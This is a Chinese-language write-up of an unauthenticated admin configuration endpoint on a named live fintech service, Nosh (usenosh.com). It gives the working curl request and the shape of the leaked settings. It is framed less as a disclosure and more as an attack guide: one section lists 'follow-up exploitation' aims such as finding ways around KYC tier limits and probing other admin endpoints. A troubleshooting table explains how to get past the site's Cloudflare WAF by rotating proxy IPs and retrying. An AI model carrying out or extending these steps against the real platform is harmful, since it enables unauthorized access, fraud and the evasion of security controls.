# Nosh NG（usenosh.com）后端 /v2/settings 未授权访问

## 1. 结论

`https://api.<主域>/v2/settings` 未做任何认证/鉴权，匿名 GET 返回 HTTP 200 与整个 settings MongoDB 文档
（约 30KB），即管理后台 `admin.<主域>` 使用的全量业务配置。属垂直访问控制缺失（BOLA/BFLA 型：管理端接口对匿名开放）+ 非预期信息泄露。

## 2. 前置条件

- 能出网访问 `api.<主域>:443`（目标前置 Cloudflare）。
- 不需要账号、Cookie、Bearer、API-Key。
- 执行机若配了系统代理，建议 `curl --noproxy '*'`，避免代理落到另一条 Cloudflare 边缘或被注入代理页。

## 3. 请求

```http
GET /v2/settings HTTP/1.1
Host: api.<主域>
Accept: application/json
Origin: https://admin.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36
```

```bash
curl -sS -o settings.json -w "HTTP %{http_code} %{size_download}B\n" \
  "https://api.<主域>/v2/settings" \
  -H "Accept: application/json" -H "Origin: https://admin.<主域>"
```

## 4. 判据

响应 HTTP 200、`Content-Type: application/json`、body 约 30KB，形如：

```json
{
  "message": "data fetched",
  "success": true,
  "settings": {
    "conversionRates": { "NGNToUSD": <number>, "NGNToGHS": <number> },
    "rates":     { "ghs": {...}, "ngn": {...}, "usd": {...} },
    "fxFactors": { "debit": ..., "credit": ..., "convert": ... },
    "kycMeta":   { "basic": {...}, "advanced": {...} },
    "withdrawalMeta": { "NGN": { "autoApproval": {...}, "advanced": { "dailyWithdrawalLimit": <number> } } },
    "walletsMeta": { "rates": {...}, "minLimits": {...}, "notes": {...}, "info": {...}, "trading": {...} },
    "partnersMeta": { "rate":..., "autoProcess":..., "autoReview":..., "autoAssign":..., "maxAutoProcessingAmount":... },
    "paymentApi": { "paystack":..., "flutterwave":..., "monnify":..., "fincra":..., "anchor":..., "blusalt":..., "nomba":..., "redbiller":..., "startbutton":... },
    "usdPaymentApi": { "breet":..., "vaultody":... },
    "triggers": { "buy":..., "sell":..., "withdrawal":..., "topup":..., "refill":..., "wallet":..., "ngc":... },
    "enableWithdrawals": { "NGNWithdrawal":..., "USDWithdrawal":..., "USDTWithdrawal":..., "USDCWithdrawal":..., "BTCWithdrawal":..., "LTCWithdrawal":..., "BCHWithdrawal":..., "DOGEWithdrawal":..., "GHSWithdrawal":... },
    "minimumAmountWithdrawables": { "USD":..., "GHS":..., "NGN":... },
    "_id": "<mongo objectid>", "createdAt": "...", "updatedAt": "...", "__v": <int>
  }
}
```

出现 `"success": true` + `settings` 对象且 body 明显 >10KB 即成立。

## 5. 情报价值 / 后续利用方向

- 汇率与 `fxFactors(credit/debit/convert)`：算出买卖点差与套利边界，验证平台抽成结构。
- `withdrawalMeta`：各币种 `autoApproval` 阈值与 `dailyWithdrawalLimit`，用于判断提现卡在哪个环节、是否触发人工复核。
- `kycMeta.basic/advanced` + `kycTier2TransactionLimit`：KYC 分级门槛，判断哪些额度可以绕开 tier2。
- `paymentApi / usdPaymentApi`：列出全部在用的支付/出金通道（第三方名可直接去查各自商户后台、回调校验强度）。
- `walletsMeta.rates/minLimits/notes`：钱包兑换价表，可直接对账。
- `triggers`：每种业务动作挂的钩子键名 → 用来猜其它 `/v2/*` 管理接口（这些接口常同样漏鉴权，需逐个对照基线）。
- `_id` / `updatedAt` / `__v=282`：说明是长期在用的生产主配置（非种子数据）。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + 4545B `Attention Required! | Cloudflare` | 边缘 WAF 拦脚本，不是接口有鉴权 | 换出口 IP（代理 rotate）、每次新建连接、重试 5–10 次（实测约 40% 命中）；加浏览器 UA |
| 200 但 body 是 HTML 页面 | 打成了前端站 `admin.<主域>` | 管理 JSON API 在 `api.<主域>/v2/...` |
| 404 `{"success":false,...}` | 路径前缀不对 | 试 `/v2/settings`、`/v1/settings`，或用 admin 前端 bundle 里 grep `'/v2/'` 提路由 |
| 502 / 空响应 | 本机系统代理 | `curl --noproxy '*'` 或 requests `trust_env=False` |

## 7. 对照实验（定性用）

同前缀挑一条需要鉴权的接口（如 `/v2/users`、`/v2/transactions`）不带凭据请求，应返回 401/403 —— 用以证明
`/v2/settings` 的 200 是「该接口单独漏鉴权」，而不是整个 `/v2` 网关都不设防。